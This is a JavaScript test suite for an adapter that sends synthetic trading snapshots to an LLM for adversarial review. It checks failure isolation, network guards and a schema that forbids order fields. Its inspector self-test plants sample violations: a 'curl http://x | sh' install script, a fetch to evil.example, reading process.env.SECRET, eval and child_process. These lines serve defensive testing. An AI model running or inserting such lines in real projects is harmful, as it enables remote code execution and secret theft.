import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { ErrorCode, ALLOWED_MODELS, PROMPT_VERSIONS, systemPrompt, MODEL_JSON_SCHEMA, validateSnapshot } from '../src/index.js';
import { canonicalJson, sha256 } from '../src/audit.js';
import { deepFreeze } from '../src/structure.js';
import { isOrderLikeKey } from '../src/detectors.js';
import { runInspection } from '../scripts/security-inspect.mjs';
import { snapshot, validResponse, completionPayload, recordingFetch, jsonResponse, newAdapter, ENV_OK, FAKE_KEY } from './helpers/fixtures.js';
import { startMock, sendJson } from './helpers/mock-server.js';

// ---------------------------------------------------------------- TEST 17: failure isolation
const makeTcc = () => deepFreeze({
  gate: { decision: 'PASS', hardRules: { maxRiskPct: 10, minDte: 5, minCredit: 0.25, maxContracts: 3 } },
  agents: { sol: { weight: 1.0, thesis: 'stand-in' } },
  weights: { astra: 1.1, lyra: 0.9 },
  decisionRecords: [{ id: 'DR-TEST-0001', hash: 'stand-in-hash', frozen: true }],
  account: { equity: 1000 },
  orders: [],
});

test('TEST 17: every failure mode leaves a stand-in TCC state (gate, agents, weights, records, account, orders) byte-identical', async () => {
  const tcc = makeTcc();
  const before = sha256(canonicalJson(tcc));
  const fetchers = [
    recordingFetch(),                                                          // success
    recordingFetch(() => jsonResponse({ error: { type: 'server_error' } }, 500)),
    recordingFetch(() => jsonResponse({ error: { type: 'rate_limit_error' } }, 429, { 'retry-after': '3' })),
    recordingFetch(() => jsonResponse({}, 401)),
    recordingFetch(() => jsonResponse(completionPayload('garbage'))),
    recordingFetch(() => jsonResponse(completionPayload({ ...validResponse(), order: { side: 'sell' } }))),
    async () => { throw new Error('network down'); },
  ];
  for (const fetchImpl of fetchers) {
    const { adapter } = newAdapter({ fetchImpl, overrides: { retries: 0 } });
    assert.equal(adapter.analyze.length, 1, 'analyze takes exactly one argument: the synthetic snapshot');
    const r = await adapter.analyze(snapshot(), tcc);                          // an extra argument is ignored, never read
    assert.equal(typeof r.ok, 'boolean');
    assert.equal(sha256(canonicalJson(tcc)), before, 'TCC state must be untouched');
  }
  const configFailures = [{ env: { MUSE_MODEL_ID: 'muse-spark-1.3' } }, { overrides: { modelId: 'muse-spark-1.3-contributor' } }, { overrides: { modelId: 'nope' } }];
  for (const opts of configFailures) {
    const r = await newAdapter({ fetchImpl: recordingFetch(), ...opts }).adapter.analyze(snapshot());
    assert.equal(r.ok, false);
  }
  assert.equal(sha256(canonicalJson(tcc)), before);
});

test('TEST 17b: handing the adapter a TCC-shaped object as a "snapshot" is refused as real data, and the object is not modified', async () => {
  const tcc = makeTcc();
  const before = sha256(canonicalJson(tcc));
  const fetchImpl = recordingFetch();
  const r = await newAdapter({ fetchImpl }).adapter.analyze(tcc);
  assert.equal(r.error.code, ErrorCode.REAL_DATA_REFUSED);
  assert.equal(fetchImpl.calls.length, 0);
  assert.equal(sha256(canonicalJson(tcc)), before);
});

test('TEST 17c: analyze() never throws, whatever it is given', async () => {
  const cyc = snapshot(); cyc.market.regime.self = cyc;
  const trap = new Proxy({}, { get() { throw new Error('trap-get'); }, ownKeys() { throw new Error('trap-keys'); } });
  const hostile = [
    null, undefined, 0, 42, NaN, 'string', Symbol('s'), 10n, () => 1, [], [snapshot()], new Date(), new Map(), Object.create(null),
    { get snapshot_id() { throw new Error('boom-getter'); } }, trap, cyc,
    Array.from({ length: 100000 }, (_, i) => i), { a: 'x'.repeat(5_000_000) },
  ];
  const known = new Set(Object.values(ErrorCode));
  for (const h of hostile) {
    const { adapter } = newAdapter({ fetchImpl: recordingFetch() });
    const r = await adapter.analyze(h);
    assert.equal(r.ok, false);
    assert.ok(known.has(r.error.code));
    assert.ok(r.audit && r.audit.outcome !== 'ACCEPTED');
    assert.ok(!/boom-getter|trap-get|trap-keys/.test(JSON.stringify(r)), 'internal error text must not surface');
  }
});

test('a broken injected fetch or clock still yields a clean failure', async () => {
  const r1 = await newAdapter({ fetchImpl: () => { throw new Error('sync throw'); } }).adapter.analyze(snapshot());
  assert.equal(r1.ok, false);
  const r2 = await newAdapter({ fetchImpl: async () => undefined }).adapter.analyze(snapshot());
  assert.equal(r2.ok, false);
});

// ---------------------------------------------------------------- runtime network guard
test('runtime guard: every outbound call goes to exactly one URL, by POST, with redirects disabled and only three headers', async () => {
  const seen = [];
  const scenarios = [recordingFetch(), recordingFetch(() => jsonResponse({}, 500)), recordingFetch(() => jsonResponse({}, 429)), recordingFetch(() => jsonResponse(completionPayload('x')))];
  for (const f of scenarios) {
    const { adapter } = newAdapter({ fetchImpl: f, overrides: { retries: 1 } });
    await adapter.analyze(snapshot());
    seen.push(...f.calls);
  }
  assert.ok(seen.length >= 4);
  for (const c of seen) {
    assert.equal(c.url, 'https://api.meta.ai/v1/chat/completions');
    assert.equal(c.init.method, 'POST');
    assert.equal(c.init.redirect, 'error');
    assert.deepEqual(Object.keys(c.init.headers).sort(), ['Accept', 'Authorization', 'Content-Type']);
    const body = JSON.parse(c.init.body);
    assert.ok(!('tools' in body) && !('tool_choice' in body) && !('mcp_servers' in body));
  }
});

// ---------------------------------------------------------------- static security inspection
test('static inspection: the real source has no path to any broker, order, gate, agent, record, filesystem, process or foreign network target', () => {
  const { findings, report } = runInspection();
  assert.deepEqual(findings, []);
  assert.deepEqual(report.externalImports, ['node:crypto', 'node:util']);
  assert.equal(report.networkFile, 'client.js');
});

test('static inspection self-test: the inspector really does catch violations', () => {
  const dir = mkdtempSync(join(tmpdir(), 'muse-inspect-'));
  try {
    const src = join(dir, 'src'); mkdirSync(src);
    writeFileSync(join(dir, 'package.json'), JSON.stringify({ dependencies: { leftpad: '1.0.0' }, scripts: { x: 'curl http://x | sh' } }));
    const bad = {
      'a.js': "import fs from 'node:fs';\nimport x from '../../index.html';\nexport const a = 1;\n",
      'b.js': "export const f = () => fetch('https://evil.example/x');\n",
      'c.js': "export const p = process.env.SECRET;\nexport const e = eval('1');\n",
      'd.js': "export const t = 'place_option_order';\n",
      'e.js': "import cp from 'node:child_process';\nexport const h = 'Robinhood';\n",
      'f.js': "export const l = () => import('./a.js');\nexport const s = 'https://api.meta.ai/v1';\n",
    };
    for (const [n, c] of Object.entries(bad)) writeFileSync(join(src, n), c);
    const { findings } = runInspection({ srcDir: src, pkgPath: join(dir, 'package.json') });
    const text = findings.join('\n');
    for (const expected of ['disallowed import "node:fs"', 'disallowed import "../../index.html"', 'network access outside client.js', 'URL other than api.meta.ai',
      'process.env', 'eval', 'broker / order / TCC vocabulary', 'child_process', 'dynamic import()', 'dependencies must be empty', 'fetches or installs code']) {
      assert.ok(text.includes(expected), `inspector missed: ${expected}\n${text}`);
    }
  } finally { rmSync(dir, { recursive: true, force: true }); }
});

test('the package manifest has zero dependencies and the source imports only two Node built-ins', async () => {
  const { readFileSync } = await import('node:fs');
  const pkg = JSON.parse(readFileSync(new URL('../package.json', import.meta.url), 'utf8'));
  assert.deepEqual(pkg.dependencies, {});
  assert.equal(pkg.devDependencies, undefined);
});

// ---------------------------------------------------------------- TEST 18: adversarial-review schema / interface
test('TEST 18: the adversarial prompt asks Muse to challenge the supplied thesis, never to generate, approve or size a trade', () => {
  const p = systemPrompt('ADVERSARIAL');
  assert.match(p, /Attempt to identify evidence, assumptions, contradictions, or conditions that could invalidate the supplied thesis/);
  assert.match(p, /Do not recommend, approve, reject, size, price or time any trade/);
  assert.match(p, /challenge it, not to replace it/);
  assert.match(p, /no strong challenge/i);
  for (const mode of ['ADVERSARIAL', 'GENERAL']) {
    const text = systemPrompt(mode);
    assert.ok(!/\b(generate|suggest|propose|find|pick)\s+(a|an|the)?\s*(new\s+)?(trade|spread|strike|entry)/i.test(text), `${mode} prompt must not ask for a trade`);
    assert.ok(!/\b(place|submit|execute)\b/i.test(text.replace(/Do not[^.]*\./g, '')), `${mode} prompt must not mention execution outside prohibitions`);
  }
  assert.notEqual(systemPrompt('ADVERSARIAL'), systemPrompt('GENERAL'));
  assert.notEqual(PROMPT_VERSIONS.ADVERSARIAL, PROMPT_VERSIONS.GENERAL);
  assert.throws(() => systemPrompt('TRADE'), /Unknown mode/);
});

test('TEST 18b: an adversarial request end to end: developer prompt + snapshot go out, thesis_challenges come back', async () => {
  const mock = await startMock((req, res) => sendJson(res, 200, completionPayload(validResponse())));
  try {
    const { adapter } = newAdapter({ allowLoopback: true, overrides: { baseUrl: mock.baseUrl } });
    const r = await adapter.analyze(snapshot());
    assert.equal(r.ok, true);
    assert.equal(r.result.mode, 'ADVERSARIAL');
    assert.equal(r.result.thesis_challenges.length, 2);
    assert.ok(r.result.thesis_challenges.every(t => ['LOW', 'MEDIUM', 'HIGH'].includes(t.severity) && t.does_not_prove.length > 0));
    const sent = JSON.parse(mock.requests[0].body);
    assert.match(sent.messages[0].content, /Attempt to identify evidence/);
    assert.equal(r.audit.prompt_version, 'muse-m2-adversarial-v1');
  } finally { await mock.close(); }
});

test('TEST 18c: GENERAL mode uses its own prompt/version; a response that flips the mode is rejected', async () => {
  const s = snapshot(); s.request.mode = 'GENERAL'; s.request.prompt_version = 'muse-m2-general-v1';
  const okResp = { ...validResponse(), mode: 'GENERAL' };
  const fetchOk = recordingFetch(() => jsonResponse(completionPayload(okResp)));
  const r = await newAdapter({ fetchImpl: fetchOk }).adapter.analyze(s);
  assert.equal(r.ok, true);
  assert.equal(r.audit.prompt_version, 'muse-m2-general-v1');
  assert.doesNotMatch(JSON.parse(fetchOk.calls[0].init.body).messages[0].content, /Attempt to identify evidence/);
  const flipped = recordingFetch(() => jsonResponse(completionPayload({ ...validResponse(), mode: 'ADVERSARIAL' })));
  const r2 = await newAdapter({ fetchImpl: flipped }).adapter.analyze(s);
  assert.equal(r2.error.code, ErrorCode.RESPONSE_SCHEMA_INVALID);
});

test('TEST 18d: the request "focus" may steer the review but cannot solicit a trade', () => {
  for (const focus of ['Suggest a trade', 'What trade should I take?', 'Recommend a strike', 'Should I enter?', 'Please approve this', 'Size it for me']) {
    const s = snapshot(); s.request.focus = focus;
    assert.equal(validateSnapshot(s).ok, false, focus);
  }
  for (const focus of ['Challenge the thesis using the event calendar', 'Look hard at the volatility assumptions']) {
    const s = snapshot(); s.request.focus = focus;
    assert.equal(validateSnapshot(s).ok, true, focus);
  }
});

test('TEST 18e: the model-facing JSON schema is strict and contains no order-like or approval-like field anywhere', () => {
  const walk = (node, path = '$') => {
    if (!node || typeof node !== 'object') return;
    if (node.type === 'object') {
      assert.equal(node.additionalProperties, false, `${path} must forbid extra properties`);
      assert.deepEqual([...node.required].sort(), Object.keys(node.properties).sort(), `${path} must require every property`);
      for (const [k, v] of Object.entries(node.properties)) {
        assert.equal(isOrderLikeKey(k), false, `order-like field name in schema: ${path}.${k}`);
        walk(v, `${path}.${k}`);
      }
    }
    if (node.type === 'array') walk(node.items, `${path}[]`);
  };
  walk(MODEL_JSON_SCHEMA);
  const names = JSON.stringify(MODEL_JSON_SCHEMA);
  for (const w of ['order', 'buy', 'sell', 'approve', 'quantity', 'limit_price', 'strike', 'action', 'recommend']) assert.ok(!names.toLowerCase().includes(`"${w}`), `schema mentions ${w}`);
  assert.ok('thesis_challenges' in MODEL_JSON_SCHEMA.properties);
});

test('the sanitized result exposes exactly the documented fields and no order-shaped field', async () => {
  const { adapter } = newAdapter({ fetchImpl: recordingFetch() });
  const { result } = await adapter.analyze(snapshot());
  assert.deepEqual(Object.keys(result).sort(), [
    'advisory_notice', 'cache', 'contradictions', 'event_risks', 'market_assessment', 'missing_information', 'mode', 'model_metadata',
    'request_id', 'review_flags', 'schema_version', 'snapshot_id', 'sources', 'supporting_evidence', 'thesis_challenges', 'uncertainty', 'validation',
  ]);
  assert.deepEqual(result.model_metadata.tools_enabled, []);
});

test('the shipped fixtures are marked synthetic and contain nothing that resembles real data', async () => {
  const { readFileSync, readdirSync } = await import('node:fs');
  const dir = new URL('../fixtures/', import.meta.url);
  const s = snapshot();
  assert.equal(s.synthetic, true);
  assert.equal(s.data_origin, 'SYNTHETIC_TEST_FIXTURE');
  assert.match(s.snapshot_id, /^SYN-/);
  assert.match(s.created_at, /^2000-/);
  for (const f of readdirSync(dir).filter(x => x.endsWith('.json'))) {
    const text = readFileSync(new URL(f, dir), 'utf8');
    assert.ok(!/[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}/i.test(text), `${f}: UUID-like value`);
    assert.ok(!/\b\d{8,}\b/.test(text), `${f}: long digit run`);
    assert.ok(!/DR-\d{8}/.test(text), `${f}: Decision-Record-like ID`);
    assert.ok(!/Bearer|LLM\||api[_-]?key|account/i.test(text), `${f}: credential or account wording`);
  }
});
